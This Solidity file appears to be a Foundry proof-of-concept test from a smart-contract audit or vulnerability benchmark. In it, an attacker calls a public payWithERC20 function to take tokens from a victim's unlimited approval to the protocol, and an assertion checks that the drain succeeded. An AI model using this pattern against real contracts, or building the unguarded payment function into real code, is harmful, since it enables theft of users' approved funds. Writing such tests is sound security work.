// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_526_L07_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xA77AC);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Victim has tokens and approves the blueprint (normal setup for paying protocol fees)
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 before = mockToken.balanceOf(ATTACKER);

        // Attacker calls the public payWithERC20 to drain victim's approved funds to himself
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 100e18, VICTIM, ATTACKER);

        uint256 afterBal = mockToken.balanceOf(ATTACKER);
        assertEq(afterBal - before, 100e18, "attacker did not drain victim funds");
    }
}
